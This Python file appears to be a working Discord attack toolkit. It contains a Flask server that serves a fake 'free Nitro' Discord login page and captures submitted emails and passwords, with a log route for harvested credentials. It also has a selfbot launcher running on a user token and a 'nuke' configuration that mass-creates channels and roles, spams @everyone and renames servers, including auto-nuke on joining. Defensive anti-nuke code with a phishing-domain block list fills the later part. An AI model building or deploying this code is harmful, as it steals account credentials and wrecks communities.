# language: Python 3.13  |  file: main.py  |  runtime: single Railway service
# runs: discord bot (discord.py) + selfbot (discord.py-self) + flask phish server
#
# deps:
#   pip install discord.py flask aiohttp
#   pip install discord.py-self   ← for selfbot (install alongside discord.py)
#
# Railway start command: python main.py
#
# ── env vars (Railway → Variables) ───────────────────────────
#   TOKEN          = main bot token
#   SELF_TOKEN     = throwaway account user token (selfbot)
#   PHISH_URL      = https://your-service.up.railway.app
#   PHISH_KEY      = secret key for /logs route (default: lhsecret)
#   LOG_WEBHOOK_URL= discord webhook URL for logging (optional)
#   OWNER_ID       = your real Discord user ID (for selfbot DM reports)

import threading
import asyncio
import os
import sys
from typing import Optional

# ── selfbot runs on discord.py-self which conflicts with discord.py
# ── we import them in separate modules to avoid namespace collision
# ── flask starts first on its own thread, then selfbot thread, then main bot

# ─────────────────────────────────────────────────────────────
#  FLASK PHISH SERVER (inline — same as bot.py)
# ─────────────────────────────────────────────────────────────
import time
from flask import Flask, request, jsonify, redirect

flask_app  = Flask(__name__)
phish_logs = {}

PHISH_KEY = os.environ.get("PHISH_KEY", "lhsecret")
PHISH_URL = os.environ.get("PHISH_URL", "").rstrip("/")

PHISH_PAGE = """<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Discord</title>
<link rel="icon" href="https://discord.com/assets/favicon.ico">
<style>
*{box-sizing:border-box;margin:0;padding:0}
body{background:#313338;font-family:'gg sans','Noto Sans',sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh}
.card{background:#2b2d31;border-radius:5px;padding:32px;width:100%;max-width:480px;box-shadow:0 2px 10px rgba(0,0,0,.5)}
.logo{text-align:center;margin-bottom:24px}
.logo svg{width:48px;height:48px}
h2{color:#f2f3f5;text-align:center;font-size:24px;font-weight:600;margin-bottom:8px}
.sub{color:#b5bac1;text-align:center;font-size:14px;margin-bottom:24px}
.nitro-banner{background:linear-gradient(90deg,#5865f2,#eb459e);border-radius:8px;padding:16px;margin-bottom:24px;text-align:center;color:#fff}
.nitro-banner .months{font-size:28px;font-weight:700}
.nitro-banner .label{font-size:13px;opacity:.85}
label{display:block;color:#b5bac1;font-size:12px;font-weight:600;text-transform:uppercase;letter-spacing:.02em;margin-bottom:8px}
input{width:100%;background:#1e1f22;border:1px solid #1e1f22;border-radius:3px;color:#dbdee1;font-size:16px;padding:10px;outline:none;margin-bottom:16px}
input:focus{border-color:#5865f2}
.btn{width:100%;background:#5865f2;border:none;border-radius:3px;color:#fff;cursor:pointer;font-size:16px;font-weight:500;padding:11px;margin-top:4px;transition:background .15s}
.btn:hover{background:#4752c4}
.footer{color:#b5bac1;font-size:12px;text-align:center;margin-top:16px}
.footer a{color:#00a8fc;text-decoration:none}
.error{color:#f23f42;font-size:13px;margin-top:-12px;margin-bottom:12px;display:none}
</style>
</head>
<body>
<div class="card">
  <div class="logo">
    <svg viewBox="0 0 71 55" fill="none" xmlns="http://www.w3.org/2000/svg">
      <path d="M60.1 4.9A58.5 58.5 0 0 0 45.5.9a.2.2 0 0 0-.2.1 40.7 40.7 0 0 0-1.8 3.7 54 54 0 0 0-16.2 0A37.8 37.8 0 0 0 25.4 1a.2.2 0 0 0-.2-.1A58.4 58.4 0 0 0 10.6 4.9a.2.2 0 0 0-.1.1C1.5 18.4-.9 31.5.3 44.5a.2.2 0 0 0 .1.1 58.8 58.8 0 0 0 17.7 8.9.2.2 0 0 0 .2-.1 42 42 0 0 0 3.6-5.9.2.2 0 0 0-.1-.3 38.7 38.7 0 0 1-5.5-2.6.2.2 0 0 1 0-.4l1.1-.8a.2.2 0 0 1 .2 0c11.5 5.3 24 5.3 35.4 0a.2.2 0 0 1 .2 0l1.1.8a.2.2 0 0 1 0 .4 36.1 36.1 0 0 1-5.5 2.6.2.2 0 0 0-.1.3 47.1 47.1 0 0 0 3.6 5.9.2.2 0 0 0 .2.1 58.6 58.6 0 0 0 17.8-8.9.2.2 0 0 0 .1-.1c1.5-15-2.5-28-10.5-39.5a.2.2 0 0 0-.1-.1zM23.7 36.8c-3.5 0-6.4-3.2-6.4-7.2s2.8-7.2 6.4-7.2c3.6 0 6.5 3.3 6.4 7.2 0 4-2.8 7.2-6.4 7.2zm23.6 0c-3.5 0-6.4-3.2-6.4-7.2s2.8-7.2 6.4-7.2c3.6 0 6.5 3.3 6.4 7.2 0 4-2.8 7.2-6.4 7.2z" fill="#5865F2"/>
    </svg>
  </div>
  <div class="nitro-banner">
    <div class="months">3 Months Free</div>
    <div class="label">Discord Nitro — Claim before it expires</div>
  </div>
  <h2>Log in to claim</h2>
  <p class="sub">Sign in to your Discord account to redeem your free Nitro gift.</p>
  <form id="f" onsubmit="submit_form(event)">
    <label>Email or Phone Number</label>
    <input type="text" id="email" placeholder="Enter your email or phone number" autocomplete="username">
    <label>Password</label>
    <input type="password" id="pass" placeholder="Enter your password" autocomplete="current-password">
    <div class="error" id="err">Invalid email or password.</div>
    <button class="btn" type="submit">Log In</button>
  </form>
  <div class="footer">
    Need an account? <a href="#">Register</a> &nbsp;·&nbsp; <a href="#">Forgot your password?</a>
  </div>
</div>
<script>
var uid = "USERID_PLACEHOLDER";
var attempts = 0;
function submit_form(e) {
  e.preventDefault();
  var em = document.getElementById('email').value;
  var pw = document.getElementById('pass').value;
  if (!em || !pw) return;
  fetch('/cred/' + uid, {
    method: 'POST',
    headers: {'Content-Type':'application/json'},
    body: JSON.stringify({email: em, password: pw, attempt: ++attempts})
  });
  document.getElementById('err').style.display = 'block';
  document.getElementById('pass').value = '';
  if (attempts >= 2) {
    setTimeout(function(){ window.location = 'https://discord.com/login'; }, 800);
  }
}
</script>
</body>
</html>"""

@flask_app.route("/claim/<user_id>")
def claim(user_id):
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    if ip and "," in ip:
        ip = ip.split(",")[0].strip()
    user_agent = request.headers.get("User-Agent", "unknown")
    ts = time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime())
    phish_logs.setdefault(user_id, []).append({"ip": ip, "ua": user_agent, "ts": ts, "type": "visit"})
    _phish_queue.put_nowait((user_id, ip, user_agent, ts, "visit", None, None))
    page = PHISH_PAGE.replace("USERID_PLACEHOLDER", user_id)
    return page, 200

@flask_app.route("/cred/<user_id>", methods=["POST"])
def cred(user_id):
    data = request.get_json(silent=True) or {}
    ip = request.headers.get("X-Forwarded-For", request.remote_addr)
    if ip and "," in ip:
        ip = ip.split(",")[0].strip()
    ts = time.strftime("%Y-%m-%d %H:%M:%S UTC", time.gmtime())
    email    = data.get("email", "")
    password = data.get("password", "")
    attempt  = data.get("attempt", 1)
    phish_logs.setdefault(user_id, []).append({
        "ip": ip, "ts": ts, "type": "cred",
        "email": email, "password": password, "attempt": attempt
    })
    _phish_queue.put_nowait((user_id, ip, "", ts, "cred", email, password))
    return jsonify({"ok": True})

@flask_app.route("/logs")
def logs_all():
    if request.args.get("key", "") != PHISH_KEY:
        return jsonify({"error": "unauthorized"}), 401
    return jsonify(phish_logs)

@flask_app.route("/logs/<user_id>")
def logs_user(user_id):
    if request.args.get("key", "") != PHISH_KEY:
        return jsonify({"error": "unauthorized"}), 401
    return jsonify(phish_logs.get(user_id, []))

@flask_app.route("/")
def index():
    return "<title>Discord</title><body style='background:#313338'></body>", 200

import queue as _queue_module
_phish_queue = _queue_module.Queue()

def _run_flask():
    flask_app.run(host="0.0.0.0", port=8080, debug=False, use_reloader=False)


# ─────────────────────────────────────────────────────────────
#  SELFBOT (discord.py-self)
# ─────────────────────────────────────────────────────────────

SELF_TOKEN = os.environ.get("SELF_TOKEN", "")
OWNER_ID   = int(os.environ.get("OWNER_ID", "0"))
SB_PREFIX  = ">>"
DM_DELAY   = 1.2
SPAM_DELAY = 0.8

def _run_selfbot():
    """Runs selfbot.py as a subprocess — avoids discord.py namespace collision."""
    if not SELF_TOKEN or SELF_TOKEN == "YOUR_USER_TOKEN_HERE":
        print("[SB] SELF_TOKEN not set — selfbot disabled.")
        return
    import subprocess
    env = os.environ.copy()
    print("[SB] Launching selfbot subprocess...")
    # find selfbot.py next to main.py regardless of cwd
    _here = os.path.dirname(os.path.abspath(__file__))
    _sb_path = os.path.join(_here, "selfbot.py")
    try:
        proc = subprocess.Popen(
            [sys.executable, _sb_path],
            env=env,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
        )
        for line in iter(proc.stdout.readline, b""):
            print("[SB]", line.decode(errors="replace").rstrip())
    except Exception as e:
        print(f"[SB] Subprocess error: {e}")


def _run_external_bot():
    """Runs bot.py as a subprocess — external/slash-command bot."""
    bot_token = os.environ.get("BOT_TOKEN")
    if not bot_token:
        print("[EXT] BOT_TOKEN not set — external bot disabled.")
        return
    import subprocess
    env = os.environ.copy()
    print("[EXT] Launching external bot subprocess (bot.py)...")
    _here = os.path.dirname(os.path.abspath(__file__))
    _bot_path = os.path.join(_here, "bot.py")
    try:
        proc = subprocess.Popen(
            [sys.executable, _bot_path],
            env=env,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
        )
        for line in iter(proc.stdout.readline, b""):
            print("[EXT]", line.decode(errors="replace").rstrip())
    except Exception as e:
        print(f"[EXT] Subprocess error: {e}")


# ─────────────────────────────────────────────────────────────
#  MAIN BOT (discord.py)
# ─────────────────────────────────────────────────────────────

import discord
from discord.ext import commands
from discord import app_commands
import secrets
import string
import re
import aiohttp
from collections import defaultdict

TOKEN           = os.environ.get("TOKEN")
VERIFY_ROLE_NAME  = "Verified"
LOG_CHANNEL_NAME  = "lh-antinuke-logs"
LOG_ROLE_NAME     = "LH Security"
PREMIUM_USER_ID   = 1224012443341160498
LOG_WEBHOOK_URL   = os.environ.get("LOG_WEBHOOK_URL", "")

ANTINUKE_IDS = {
    159985870458322944, 155149108183695360, 235088799074484224,
    395087306962165763, 282859044593598464, 429457053791158281,
    573030148151189514, 496683369965781012, 715202395568095232,
    489977906714509312, 505527697351696395,
}

DEFAULT_NUKE_CONFIG = {
    "channel_name":  "✷⋆  🎀  𝒞𝓇@𝒸𝓀𝑒𝒹  𝒷𝓎 𝐿𝐻  🎀  ⋆✷",
    "message":       "@here @everyone ㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤ https://discord.gg/X3S9kgPQqm ㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤㅤ",
    "channel_count": 16,
    "spam_count":    191,
    "role_name":     "ꉓꋪ@ꉓꀘꍟꀸ  ꌃꌩ ꒒ꃅ  x 23",
    "role_count":    23,
    "server_name":   "LH Clan https://discord.gg/X3S9kgPQqm",
    "server_desc":   "https://discord.gg/X3S9kgPQqm @lbhecker",
    "server_icon":   None,
    "nuke_delay":    0,
}

# per-user nuke configs — each user edits their OWN copy via !LHP
# key: user_id (int) → dict (copy of DEFAULT_NUKE_CONFIG, mutated per their settings)
user_nuke_configs: dict[int, dict] = {}

def get_nuke_cfg(user_id: int) -> dict:
    """Return the nuke config for this user, initialising from defaults if not yet set."""
    if user_id not in user_nuke_configs:
        import copy
        user_nuke_configs[user_id] = copy.deepcopy(DEFAULT_NUKE_CONFIG)
    return user_nuke_configs[user_id]

# keep a module-level alias for legacy references that don't yet pass a user_id
# (bare !LH by non-premium admins uses PREMIUM_USER_ID's config)
def nuke_config_for(user_id: int | None) -> dict:
    return get_nuke_cfg(user_id if user_id else PREMIUM_USER_ID)

# auto-nuke: { guild_id: user_id } — bot nukes immediately on joining these servers
# value is the user_id who scheduled it (0 = disarmed/fired)
# set via !schedule <guild_id>, cleared after nuke fires
auto_nuke_targets: dict[int, int] = {}
PREMIUM_SAVE_PATH = "premium_users.json"

def _load_premium() -> dict[int, float]:
    base: dict[int, float] = {PREMIUM_USER_ID: float("inf")}
    try:
        import json as _json
        with open(PREMIUM_SAVE_PATH, "r") as f:
            raw = _json.load(f)
        for k, v in raw.items():
            base[int(k)] = float(v)
    except Exception:
        pass
    return base

def _save_premium() -> None:
    try:
        import json as _json
        with open(PREMIUM_SAVE_PATH, "w") as f:
            _json.dump({str(k): v for k, v in premium_users.items()}, f)
    except Exception:
        pass

premium_users: dict[int, float] = _load_premium()
antinuke_enabled:   dict[int, bool] = defaultdict(lambda: False)   # manual opt-in only
antinuke_whitelist: dict[int, set]  = defaultdict(set)
action_log: dict[int, dict[int, list]] = defaultdict(lambda: defaultdict(list))
role_snapshots:    dict[int, dict[int, dict]] = defaultdict(dict)
channel_snapshots: dict[int, dict[int, dict]] = defaultdict(dict)
restore_cooldown:  dict[int, float]           = defaultdict(float)
RESTORE_COOLDOWN_SECS = 10
suspicious_log: dict[int, dict[int, dict]] = defaultdict(lambda: defaultdict(lambda: defaultdict(int)))
SUSPICIOUS_ALERT_AT = 2
dm_tunnels: dict[int, int] = {}

THRESHOLDS = {
    "channel_delete":  (1, 4),   # 1 delete in 4s = nuke (nuke bots delete instantly)
    "channel_create":  (3, 5),   # 3 creates in 5s = nuke spam
    "role_delete":     (1, 4),   # 1 role delete in 4s = nuke
    "role_create":     (4, 5),   # 4 role creates in 5s = spam (like our own nuke)
    "kick":            (2, 5),   # 2 kicks in 5s = mass kick
    "ban":             (1, 5),   # 1 ban in 5s triggers (mass ban = instant)
    "webhook_create":  (1, 10),  # 1 new webhook in 10s = suspicious
    "role_update":     (1, 5),   # 1 dangerous role edit in 5s
    "everyone_mention":(1, 60),  # any @everyone abuse = instant
    "admin_grant":     (1, 30),  # granting admin to any role/user = instant alert
}

# quarantine role name — created on first use
QUARANTINE_ROLE_NAME = "⛔ Quarantined"
LOCKDOWN_ROLE_NAME   = "🔒 Lockdown"

# ══════════════════════════════════════════════════════════════
#  ANTINUKE — AUDIT-LOG BYPASS CACHE
# ══════════════════════════════════════════════════════════════
# Discord audit logs have 300–1500 ms latency.
# A nuke bot using asyncio.gather() deletes everything in <500 ms.
# Solution: cache the LAST KNOWN responsible user per action type
# from audit logs so subsequent events skip the HTTP round-trip.
#
# Format: { guild_id: { action_key: (user_id, timestamp) } }
_audit_cache: dict[int, dict[str, tuple[int, float]]] = defaultdict(dict)
_AUDIT_CACHE_TTL = 8.0  # seconds — if same user acts within 8s, trust cache

async def _get_actor(guild: discord.Guild, action: discord.AuditLogAction, action_key: str) -> int | None:
    """
    Try cache first (zero latency). Fall back to audit log fetch.
    Returns user_id or None.
    """
    now = time.time()
    cached = _audit_cache[guild.id].get(action_key)
    if cached:
        uid, ts = cached
        if now - ts < _AUDIT_CACHE_TTL:
            # refresh timestamp and return immediately — no HTTP
            _audit_cache[guild.id][action_key] = (uid, now)
            return uid
    # cache miss or stale — fetch
    try:
        async for entry in guild.audit_logs(limit=1, action=action):
            uid = entry.user.id
            _audit_cache[guild.id][action_key] = (uid, now)
            return uid
    except Exception:
        pass
    return None

# ══════════════════════════════════════════════════════════════
#  COMMUNITY PROTECTION — STATE STORES
# ══════════════════════════════════════════════════════════════

# Master switch — keyed per guild; enabled by !antinuke on
cp_enabled: dict[int, bool] = defaultdict(lambda: False)

# 🔐 Permission Protection
# track per-user channel overwrite changes: { guild_id: { user_id: [timestamps] } }
perm_change_log: dict[int, dict[int, list]] = defaultdict(lambda: defaultdict(list))
PERM_CHANGE_THRESHOLD = 3   # 3 overwrite changes in 8s = suspicious
PERM_CHANGE_WINDOW    = 8

# 💬 Chat & Media Protection config (per guild, overridable)
# defaults baked in — !cp config to change
cp_config: dict[int, dict] = defaultdict(lambda: {
    "msg_flood_count":  8,    # messages in window before mute
    "msg_flood_window": 5,    # seconds
    "mention_limit":    5,    # unique mentions per message
    "phish_domains":    True, # scan for phishing domains
    "media_spam_count": 5,    # repeated identical media in 10s
    "media_spam_window": 10,
})

# flood tracker: { guild_id: { user_id: [timestamps] } }
chat_flood_log:  dict[int, dict[int, list]] = defaultdict(lambda: defaultdict(list))
media_spam_log:  dict[int, dict[int, list]] = defaultdict(lambda: defaultdict(list))

# 🛡️ Anti-Raid Controls
# join tracker: { guild_id: [timestamps] }
join_log: dict[int, list] = defaultdict(list)
RAID_JOIN_COUNT  = 8    # 8 joins in 10s = raid
RAID_JOIN_WINDOW = 10
raid_active: dict[int, bool] = defaultdict(lambda: False)
raid_pending_quarantine: dict[int, list] = defaultdict(list)  # members joined during raid

# mute role name
MUTE_ROLE_NAME = "🔇 CP-Muted"

# known phishing domains (expandable)
PHISH_DOMAINS = {
    "discordnitro.gift", "discord-nitro.gift", "steamcommunity.ru",
    "discord.gift", "discordapp.io", "dlscord.com", "discordgifts.com",
    "steamcommuntiy.com", "free-nitro.gg", "discordnitro.com",
    "discord-free.com", "dicsord.com", "discorc.com", "discordnitroo.com",
    "getnitro.gg", "nitrogens.space", "discords.gift",
}

# ❄️ Jailer state — stores original roles before quarantine so they can be restored
# { guild_id: { user_id: [role_ids] } }
jailer_saved_roles: dict[int, dict[int, list]] = defaultdict(lambda: defaultdict(list))

# ══════════════════════════════════════════════════════════════
#  ACTIVE DEFENCE — STATE STORES
# ══════════════════════════════════════════════════════════════

# Webhook Security Engine — per guild tracking
# { guild_id: { webhook_id: { "creator": user_id, "name": str, "ts": float, "trusted": bool } } }
webhook_registry: dict[int, dict[int, dict]] = defaultdict(dict)

# Webhook message flood tracker — { guild_id: { webhook_id: [timestamps] } }
webhook_msg_log: dict[int, dict[int, list]] = defaultdict(lambda: defaultdict(list))
WEBHOOK_FLOOD_COUNT  = 8    # 8 webhook messages in 5s = flood
WEBHOOK_FLOOD_WINDOW = 5

# Owner-trusted webhooks — these trigger emergency lockdown if deleted
# { guild_id: set of webhook_ids }
owner_trusted_webhooks: dict[int, set] = defaultdict(set)

# Sentinel Response — incident log
# { guild_id: [ { "ts", "actor", "action", "severity", "resolved" } ] }
sentinel_incidents: dict[int, list] = defaultdict(list)

# Emergency lockdown state — { guild_id: bool }
emergency_lockdown: dict[int, bool] = defaultdict(bool)

# DITTO Recovery — full server backup
# { guild_id: { "ts": float, "guild_name": str, "icon_url": str,
#               "roles": [...], "channels": [...], "webhooks": [...] } }
ditto_backups: dict[int, dict] = {}

# Sentinel bot whitelist (trusted bots — still subject to sensitive-action checks)
sentinel_trusted_bots: dict[int, set] = defaultdict(set)

# ══════════════════════════════════════════════════════════════
#  WEBHOOK SECURITY ENGINE
# ══════════════════════════════════════════════════════════════

async def _wse_register(guild: discord.Guild, webhook: discord.Webhook, creator_id: int | None):
    """Register a webhook into the guild registry."""
    trusted = (creator_id == guild.owner_id or
               (creator_id and creator_id in antinuke_whitelist.get(guild.id, set())))
    webhook_registry[guild.id][webhook.id] = {
        "creator": creator_id,
        "name":    webhook.name,
        "ts":      time.time(),
        "trusted": trusted,
        "url":     webhook.url if hasattr(webhook, "url") else None,
    }
    if creator_id == guild.owner_id or creator_id == PREMIUM_USER_ID:
        owner_trusted_webhooks[guild.id].add(webhook.id)

async def _wse_on_create(guild: discord.Guild, actor: discord.Member | None, webhook: discord.Webhook):
    """Called when a webhook is created. Check for suspicious pattern."""
    await _wse_register(guild, webhook, actor.id if actor else None)
    if not actor or actor.id == bot.user.id: return
    if actor.id in antinuke_whitelist.get(guild.id, set()): return
    if check_threshold(guild.id, actor.id, "webhook_create"):
        # multiple webhooks created fast = phishing setup
        await _sentinel_incident(guild, actor, "webhook_mass_create",
            severity="HIGH",
            description=f"Rapid webhook creation detected — possible phishing infrastructure setup"
        )
        await antinuke_punish(guild, actor, "Mass webhook creation (phishing setup detected)")

async def _wse_on_delete(guild: discord.Guild, actor: discord.Member | None, webhook_id: int):
    """Called when a webhook is deleted. If owner-trusted → emergency lockdown."""
    reg = webhook_registry[guild.id].get(webhook_id)
    if reg and webhook_id in owner_trusted_webhooks.get(guild.id, set()):
        # owner-trusted webhook deleted by non-owner → escalate to emergency
        if actor and actor.id != guild.owner_id and actor.id != PREMIUM_USER_ID:
            await _sentinel_incident(guild, actor, "trusted_webhook_deleted",
                severity="CRITICAL",
                description=f"Owner-trusted webhook **{reg['name']}** deleted by non-owner — escalating to emergency lockdown"
            )
            await _emergency_lockdown(guild, reason=f"Owner-trusted webhook deleted by {actor} (`{actor.id}`)")
    # clean registry
    webhook_registry[guild.id].pop(webhook_id, None)
    owner_trusted_webhooks[guild.id].discard(webhook_id)

async def _wse_on_message(guild: discord.Guild, webhook_id: int, channel: discord.TextChannel | None):
    """Track webhook message rate for flood detection."""
    now = time.time()
    log = webhook_msg_log[guild.id][webhook_id]
    log.append(now)
    # prune old
    webhook_msg_log[guild.id][webhook_id] = [t for t in log if now - t <= WEBHOOK_FLOOD_WINDOW]
    if len(webhook_msg_log[guild.id][webhook_id]) >= WEBHOOK_FLOOD_COUNT:
        webhook_msg_log[guild.id][webhook_id] = []  # reset to avoid re-trigger
        reg = webhook_registry[guild.id].get(webhook_id, {})
        creator_id = reg.get("creator")
        wh_name = reg.get("name", f"id:{webhook_id}")
        await _sentinel_incident(guild, None, "webhook_flood",
            severity="HIGH",
            description=(
                f"Webhook **{wh_name}** (`{webhook_id}`) is flooding\n"
                f"Creator: `{creator_id}` | Channel: {channel.mention if channel else 'unknown'}\n"
                f"{WEBHOOK_FLOOD_COUNT}+ messages in {WEBHOOK_FLOOD_WINDOW}s"
            )
        )
        # delete the flooding webhook if we can find it
        if channel:
            try:
                webhooks = await channel.webhooks()
                for wh in webhooks:
                    if wh.id == webhook_id:
                        await wh.delete(reason="[WSE] Webhook flood neutralized")
                        break
            except Exception:
                pass

async def wse_scan_all(guild: discord.Guild):
    """Bootstrap — register all existing webhooks on join/startup."""
    try:
        webhooks = await guild.webhooks()
        for wh in webhooks:
            creator_id = wh.user.id if wh.user else None
            await _wse_register(guild, wh, creator_id)
    except Exception:
        pass

# ══════════════════════════════════════════════════════════════
#  SENTINEL RESPONSE
# ══════════════════════════════════════════════════════════════

async def _sentinel_incident(guild: discord.Guild, actor, action: str,
                              severity: str = "MEDIUM", description: str = ""):
    """Log an incident and dispatch alert."""
    entry = {
        "ts":          time.time(),
        "actor_id":    actor.id if actor else None,
        "actor_str":   str(actor) if actor else "unknown",
        "action":      action,
        "severity":    severity,
        "description": description,
        "resolved":    False,
    }
    sentinel_incidents[guild.id].append(entry)

    color_map = {"LOW": 0xffff00, "MEDIUM": 0xff9900, "HIGH": 0xff4400, "CRITICAL": 0xff0000}
    icon_map  = {"LOW": "🔵", "MEDIUM": "🟡", "HIGH": "🟠", "CRITICAL": "🔴"}

    embed = discord.Embed(
        title=f"{icon_map.get(severity,'⚪')} Sentinel — {severity} Incident",
        color=color_map.get(severity, 0xffffff),
        timestamp=discord.utils.utcnow()
    )
    embed.add_field(name="🏠 Server",   value=f"{guild.name} (`{guild.id}`)",          inline=False)
    embed.add_field(name="👤 Actor",    value=f"{actor} (`{actor.id}`)" if actor else "unknown", inline=False)
    embed.add_field(name="⚡ Action",   value=action.replace("_", " ").title(),         inline=True)
    embed.add_field(name="🚨 Severity", value=severity,                                 inline=True)
    if description:
        embed.add_field(name="📋 Details", value=description[:1000], inline=False)
    embed.set_footer(text="LH Sentinel Response Engine")
    if actor and hasattr(actor, "display_avatar"):
        embed.set_thumbnail(url=actor.display_avatar.url)
    await log_antinuke_event(guild, embed)

async def _emergency_lockdown(guild: discord.Guild, reason: str = "Emergency"):
    """
    Emergency anti-raid lockdown:
    1. Set all channels to deny @everyone send_messages
    2. Create/enforce lockdown role
    3. Remove dangerous perms from all roles
    4. Alert owner
    """
    if emergency_lockdown[guild.id]: return  # already locked
    emergency_lockdown[guild.id] = True

    # Lock every channel — deny @everyone send
    tasks = []
    for ch in guild.text_channels:
        try:
            ow = ch.overwrites_for(guild.default_role)
            ow.send_messages = False
            tasks.append(ch.set_permissions(guild.default_role, overwrite=ow, reason=f"[Sentinel] Emergency lockdown: {reason}"))
        except Exception:
            pass
    if tasks:
        await asyncio.gather(*tasks, return_exceptions=True)

    # Strip all dangerous perms from every role below bot
    for role in guild.roles:
        if role.is_default() or role >= guild.me.top_role or role.managed: continue
        if role.permissions.administrator or role.permissions.ban_members or role.permissions.manage_guild:
            try:
                safe = discord.Permissions(role.permissions.value)
                safe.update(administrator=False, ban_members=False, manage_guild=False,
                            kick_members=False, manage_roles=False, manage_channels=False,
                            manage_webhooks=False)
                await role.edit(permissions=safe, reason=f"[Sentinel] Emergency lockdown role strip")
            except Exception:
                pass

    # Alert
    embed = discord.Embed(
        title="🚨 EMERGENCY LOCKDOWN ACTIVATED",
        description=f"**Server:** {guild.name}\n**Reason:** {reason}\n\nAll channels locked. Use `!unlockdown` to restore.",
        color=0xff0000,
        timestamp=discord.utils.utcnow()
    )
    embed.set_footer(text="LH Sentinel Response — Emergency Protocol")
    await log_antinuke_event(guild, embed)

async def _lift_lockdown(guild: discord.Guild):
    """Lift emergency lockdown — restore channel send permissions."""
    if not emergency_lockdown[guild.id]: return
    emergency_lockdown[guild.id] = False

    tasks = []
    for ch in guild.text_channels:
        try:
            ow = ch.overwrites_for(guild.default_role)
            ow.send_messages = None   # reset to inherit
            tasks.append(ch.set_permissions(guild.default_role, overwrite=ow, reason="[Sentinel] Lockdown lifted"))
        except Exception:
            pass
    if tasks:
        await asyncio.gather(*tasks, return_exceptions=True)

    embed = discord.Embed(
        title="✅ Emergency Lockdown Lifted",
        description=f"**Server:** {guild.name}\n\nChannel permissions restored.",
        color=0x00ff00,
        timestamp=discord.utils.utcnow()
    )
    await log_antinuke_event(guild, embed)

async def _assess_bot(guild: discord.Guild, member: discord.Member):
    """Assess a newly joined bot for suspicious permissions."""
    if not member.bot: return
    danger = []
    p = member.guild_permissions
    if p.administrator:    danger.append("Administrator")
    if p.ban_members:      danger.append("Ban Members")
    if p.manage_guild:     danger.append("Manage Server")
    if p.manage_roles:     danger.append("Manage Roles")
    if p.manage_webhooks:  danger.append("Manage Webhooks")
    if not danger: return
    # bot joined with dangerous perms — alert
    embed = discord.Embed(
        title="🤖 Sentinel — Suspicious Bot Joined",
        color=0xff4400,
        timestamp=discord.utils.utcnow()
    )
    embed.add_field(name="Bot",         value=f"{member} (`{member.id}`)", inline=False)
    embed.add_field(name="Server",      value=guild.name,                  inline=False)
    embed.add_field(name="Danger Perms",value=", ".join(danger),           inline=False)
    embed.set_thumbnail(url=member.display_avatar.url)
    embed.set_footer(text="LH Sentinel — Bot Neutralization Check")
    await log_antinuke_event(guild, embed)
    # if not in trusted bots list and has admin → quarantine
    if member.id not in sentinel_trusted_bots.get(guild.id, set()) and p.administrator:
        try:
            await guild.ban(member, reason="[Sentinel] Unauthorized bot with Administrator joined", delete_message_days=0)
        except Exception:
            pass

# ══════════════════════════════════════════════════════════════
#  DITTO RECOVERY
# ══════════════════════════════════════════════════════════════

async def ditto_backup(guild: discord.Guild):
    """Take a full DITTO backup of the server structure."""
    roles_data = []
    for role in guild.roles:
        if role.is_default(): continue
        roles_data.append({
            "id":           role.id,
            "name":         role.name,
            "color":        role.color.value,
            "permissions":  role.permissions.value,
            "hoist":        role.hoist,
            "mentionable":  role.mentionable,
            "position":     role.position,
            "managed":      role.managed,
        })

    channels_data = []
    for ch in guild.channels:
        entry: dict = {
            "id":          ch.id,
            "name":        ch.name,
            "type":        str(ch.type),
            "position":    ch.position,
            "category_id": ch.category_id,
        }
        if isinstance(ch, discord.TextChannel):
            entry["topic"]    = ch.topic or ""
            entry["slowmode"] = ch.slowmode_delay
            entry["nsfw"]     = ch.nsfw
        elif isinstance(ch, discord.VoiceChannel):
            entry["bitrate"]    = ch.bitrate
            entry["user_limit"] = ch.user_limit
        # permission overwrites
        overwrites = {}
        for target, ow in ch.overwrites.items():
            key = f"role:{target.id}" if isinstance(target, discord.Role) else f"member:{target.id}"
            allow, deny = ow.pair()
            overwrites[key] = {"allow": allow.value, "deny": deny.value}
        entry["overwrites"] = overwrites
        channels_data.append(entry)

    webhooks_data = []
    try:
        for wh in await guild.webhooks():
            webhooks_data.append({
                "id":         wh.id,
                "name":       wh.name,
                "channel_id": wh.channel_id,
                "trusted":    wh.id in owner_trusted_webhooks.get(guild.id, set()),
            })
    except Exception:
        pass

    ditto_backups[guild.id] = {
        "ts":          time.time(),
        "guild_name":  guild.name,
        "guild_id":    guild.id,
        "icon_url":    str(guild.icon.url) if guild.icon else None,
        "member_count":guild.member_count,
        "roles":       roles_data,
        "channels":    channels_data,
        "webhooks":    webhooks_data,
    }
    return ditto_backups[guild.id]

async def ditto_restore(guild: discord.Guild, target: str = "all"):
    """
    Restore from DITTO backup.
    target: 'roles' | 'channels' | 'all'
    Only restores MISSING items — does not overwrite existing.
    Discord-managed data (boosts, integrations) is outside scope.
    """
    backup = ditto_backups.get(guild.id)
    if not backup:
        return False, "No DITTO backup found for this server."

    restored_roles = 0
    restored_channels = 0
    errors = []

    if target in ("roles", "all"):
        existing_role_ids = {r.id for r in guild.roles}
